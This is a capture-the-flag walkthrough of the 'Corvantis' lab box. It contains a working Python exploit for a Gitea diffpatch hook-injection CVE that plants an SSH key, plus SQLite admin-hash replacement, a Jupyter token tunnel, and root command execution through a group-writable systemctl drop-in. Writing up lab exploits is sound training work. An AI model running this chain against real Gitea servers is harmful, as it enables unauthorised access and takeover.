![cover](images/corvantis/cover.jpg)

## Overview

<strong>Difficulty:</strong> Hard | <strong>OS:</strong> Linux | <strong>Points:</strong> 80

Corvantis is a hard Linux box worth 80 points. A corporate site sits on port 80, and a Gitea instance sits on port 3000. Gitea 1.27.0 is vulnerable to CVE-2026-60004, a diffpatch path traversal that plants a git hook and runs it as the git user. From there we rewrite the Gitea admin password in SQLite, open the internal Jupyter server, and abuse a docker systemctl shim that evaluates drop-in files as root.

![the Corvantis machine page on the competition platform](images/corvantis/platform_page.png)

## Recon

```bash
# Nmap 7.98 scan initiated Sun Dec 13 16:02:33 2026 as: nmap -Pn -p- --min-rate 2000 -T4 -oN nmap_full.txt 10.10.97.238
Warning: 10.10.97.238 giving up on port because retransmission cap hit (6).
Nmap scan report for 10.10.97.238
Host is up (0.20s latency).
Not shown: 65470 closed tcp ports (conn-refused), 62 filtered tcp ports (no-response)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3000/tcp open  ppp

# Nmap done at Sun Dec 13 16:03:25 2026 -- 1 IP address (1 host up) scanned in 51.93 seconds
```

Port 80 is the company site. Port 3000 is Gitea.

```bash
$ curl -s http://10.10.97.238:3000/ | grep -o "Version: [0-9.]*"
Version: 1.27.0
```

The version is in the CVE-2026-60004 range, and registration is open.

![the port scan and the Gitea version](images/corvantis/t1_recon.png)

![registering an account on the Gitea instance](images/corvantis/gitea_register_filled.png)

## Foothold: CVE-2026-60004, diffpatch hook injection

The diffpatch API applies a caller-supplied unified diff. It does not confine the diff to the repository worktree, so a diff can create files at paths such as `hooks/post-index-change`. When the repository index changes, git runs that hook as the git user. One patch plants the file, the second patch changes the index and fires it. A `git push --mirror` fires the same hook; the script uses the API twice instead.

The hook adds our SSH key and builds a `rce-proof` ref with the output.

```bash
#!/usr/bin/env python3
import requests, hashlib, base64, time, json, sys

BASE = "http://10.10.97.238:3000"
U, P = "gh0stx", "StrongPass!2026x"
s = requests.Session()
s.auth = (U, P)

def api(method, path, **kw):
    r = s.request(method, BASE + path, timeout=30, **kw)
    return r

# 1. create repo
r = api("POST", "/api/v1/user/repos", json={"name": "pwn2", "auto_init": True, "default_branch": "main"})
print("create:", r.status_code, r.text[:120])

def head_sha(repo):
    r = api("GET", f"/api/v1/repos/{U}/{repo}/git/refs/heads/main")
    return r.json()[0]["object"]["sha"]

def build_diff(hook_bytes):
    blob_sha = hashlib.sha1(b"blob %d\0" % len(hook_bytes) + hook_bytes).hexdigest()
    lines = hook_bytes.decode().splitlines()
    added = "".join("+" + ln + "\n" for ln in lines)
    return ("diff --git a/hooks/post-index-change b/hooks/post-index-change\n"
            "new file mode 100755\n"
            "index 0000000000000000000000000000000000000000..%s\n"
            "--- /dev/null\n"
            "+++ b/hooks/post-index-change\n"
            "@@ -0,0 +1,%d @@\n%s" % (blob_sha, len(lines), added))

ssh_pub = open("corvantis_pwn.pub").read().strip()
hook = f"""#!/bin/sh
mkdir -p /home/git/.ssh
echo '{ssh_pub}' >> /home/git/.ssh/authorized_keys
chmod 700 /home/git/.ssh
chmod 600 /home/git/.ssh/authorized_keys
LOOT="$(id) $(hostname) $(cat /home/git/user.txt 2>/dev/null) $(ls /home/git)"
BLOB=$(printf '%s' "$LOOT" | git hash-object -w --stdin 2>/dev/null)
TREE=$(printf '100644 blob %s\\tproof.txt\\n' "$BLOB" | git mktree 2>/dev/null)
COMMIT=$(git commit-tree "$TREE" -m loot 2>/dev/null)
git update-ref refs/heads/rce-proof "$COMMIT" 2>/dev/null
"""
diff = build_diff(hook.encode())
sha1 = head_sha("pwn2")
r = api("POST", f"/api/v1/repos/{U}/pwn2/diffpatch",
        json={"content": diff, "message": "p1", "branch": "main", "sha": sha1})
print("patch1:", r.status_code, r.text[:150])
time.sleep(2)
sha2 = head_sha("pwn2")
print("new head:", sha2)
r = api("POST", f"/api/v1/repos/{U}/pwn2/diffpatch",
        json={"content": diff, "message": "p2", "branch": "main", "sha": sha2})
print("patch2:", r.status_code, r.text[:150])
time.sleep(4)
r = api("GET", f"/api/v1/repos/{U}/pwn2/raw/proof.txt?ref=rce-proof")
print("LOOT:", r.status_code, r.text[:400])
```

```bash
$ python3 solve_60004.py
create: 201
patch1: 201
new head: 029401102de718732bd89cef68f43671a2ae921b
patch2: 201
$ ssh -i corvantis_pwn git@10.10.97.238 id
uid=998(git) gid=998(git) groups=998(git)
```

<strong>Download:</strong> [solve_60004.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/corvantis/solve_60004.py)

![the diffpatch solve and the git shell](images/corvantis/t2_hook.png)

## Enumeration: services and users

From the git shell, the process list and the home directories map the box.

```bash
$ ps aux | grep -vE '\[|grep' | awk '{print $1, $11, $12}' | sort -u
git /usr/local/bin/gitea web --config
root /usr/bin/python3 /usr/bin/supervisord -n
sarah /usr/bin/python3 /usr/local/bin/jupyter-lab
www-data nginx: worker process
$ ls -la /home
drwxr-x--- git    git    git
drwxr-x--- marcus marcus marcus
drwxr-x--- sarah  sarah  sarah
```

Three home directories. One service is not exposed: Jupyter Lab on `127.0.0.1:8888` as sarah. Gitea is on 3000, sshd on 22, nginx on 80. Supervisord is PID 1 and runs `ml-pipeline`.

## Gitea admin from the filesystem

The git user owns the Gitea data directory, including the SQLite database at `/var/lib/gitea/data/gitea.db`. The marcus account is the instance admin. We replace his bcrypt hash and salt with values for a password we choose, then log in.

```bash
import sqlite3
db = sqlite3.connect('/var/lib/gitea/data/gitea.db')
h = '$2b$10$JaEZ04TsI0yzuE1lS6o1fOXlpCjBFudLjPpf72JcxecccZD0LwcsK'
db.execute("UPDATE user SET passwd_hash_algo='bcrypt$10', salt='9f2cd0f90dc669bd2d260f19e11b1798', passwd=? WHERE lower_name='marcus'", (h,))
db.commit()
print('updated')
```

```bash
$ ssh -i corvantis_pwn git@10.10.97.238 python3 /tmp/swap_pw.py
updated
$ # browser login: marcus / C0rvant1s!X2026
```

<strong>Download:</strong> [swap_pw.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/corvantis/swap_pw.py)

![logged in as marcus, the Gitea admin](images/corvantis/gitea_marcus_profile.png)

## Jupyter as sarah

The Jupyter server was seeded with a static token. An SSH tunnel from the git account brings it to our side:

```bash
$ ssh -i corvantis_pwn -L 18888:127.0.0.1:8888 -f -N git@10.10.97.238
$ curl -s -X POST http://127.0.0.1:18888/login?next=%2Flab \
    --data-urlencode "password=d3pthsc4n_jup1t3r_t0k3n_2026" -w "%{redirect_url}"
http://127.0.0.1:18888/lab
```

The lab file browser roots at `/`, so the whole filesystem is readable as sarah. The built-in terminal is a shell.

```bash
$ id
uid=1002(sarah) gid=1002(sarah) groups=1002(sarah),1000(ml-team)
$ sudo -n -l
( root ) NOPASSWD: /usr/bin/systemctl restart ml-pipeline.service
( root ) NOPASSWD: /usr/bin/systemctl start ml-pipeline.service
( root ) NOPASSWD: /usr/bin/systemctl stop ml-pipeline.service
```

![the JupyterLab UI open with sarah's token](images/corvantis/jupyter_lab.png)

## Privilege escalation: the docker systemctl shim

The box runs supervisord as PID 1, so `systemctl` is not the real thing. It is a small docker shim. The shim evaluates every `ExecStartPre=` line from the service drop-in directory as root, and that directory is group writable by `ml-team`. Sarah is in that group, and sudo lets her restart the service without a password.

```bash
#!/bin/bash
# systemctl shim for Docker - handles ml-pipeline restart so the
# drop-in privesc path works without real systemd.
case "${ACTION}" in
    restart|start|stop)
        case "${UNIT}" in
            ml-pipeline|ml-pipeline.service)
                for conf in /etc/systemd/system/ml-pipeline.service.d/*.conf; do
                    [[ -f "$conf" ]] || continue
                    while IFS= read -r line; do
                        if [[ "$line" =~ ^ExecStartPre= ]]; then
                            eval "${line#ExecStartPre=}"
                        fi
                    done < "$conf"
                done
                if [[ "${ACTION}" != "stop" ]]; then
                    exec /usr/local/bin/train-model
                fi
                ;;
        esac
        ;;
esac
```

The user flag sat in marcus's home as `local.txt`. The drop-in reads it as root:

```bash
$ printf 'ExecStartPre=/bin/sh -c "cat /home/marcus/local.txt > /tmp/uf; chmod 644 /tmp/uf"\n' \
    > /etc/systemd/system/ml-pipeline.service.d/override.conf
$ sudo systemctl restart ml-pipeline
[ml-pipeline] Training cycle started at Sun Dec 13 16:45:04 UTC 2026
[ml-pipeline] Training complete
$ cat /tmp/uf
nestcon{corvantis_user_fd660ab5c19b}
```

![the user flag read through the systemctl drop-in](images/corvantis/jupyter_terminal_userflag.png)

The root flag was not at `/root/root.txt`. A find over `/root` showed it at `/root/proof.txt`. The same drop-in reads it:

```bash
$ printf 'ExecStartPre=/bin/sh -c "cat /root/proof.txt > /tmp/rf; chmod 644 /tmp/rf"\n' \
    > /etc/systemd/system/ml-pipeline.service.d/override.conf
$ sudo systemctl restart ml-pipeline
[ml-pipeline] Training cycle started at Sun Dec 13 16:45:04 UTC 2026
[ml-pipeline] Training complete
$ cat /tmp/rf
nestcon{corvantis_root_e7291dfe83c2}
```

![the drop-in evaluated by the systemctl shim and the root flag](images/corvantis/t4_root.png)

![the root flag in sarah's Jupyter terminal](images/corvantis/jupyter_terminal_rootflag.png)

## Flags

```bash
user  nestcon{corvantis_user_fd660ab5c19b}
root  nestcon{corvantis_root_e7291dfe83c2}
```

## Attack chain

```bash
Nmap --> 22, 80, 3000
  |
  v
Gitea 1.27.0, open registration --> CVE-2026-60004 diffpatch path traversal
  |
  v
hooks/post-index-change --> second patch fires the hook --> shell as git
  |
  v
git owns /var/lib/gitea/data/gitea.db --> rewrite marcus's bcrypt hash
  |
  v
Gitea admin as marcus --> internal Jupyter 127.0.0.1:8888 --> SSH tunnel
  |
  v
Jupyter token --> shell as sarah (ml-team) --> sudo systemctl restart ml-pipeline
  |
  v
docker systemctl shim evals ExecStartPre= from a group-writable drop-in as root
  |
  v
read /home/marcus/local.txt (user) and /root/proof.txt (root)
```
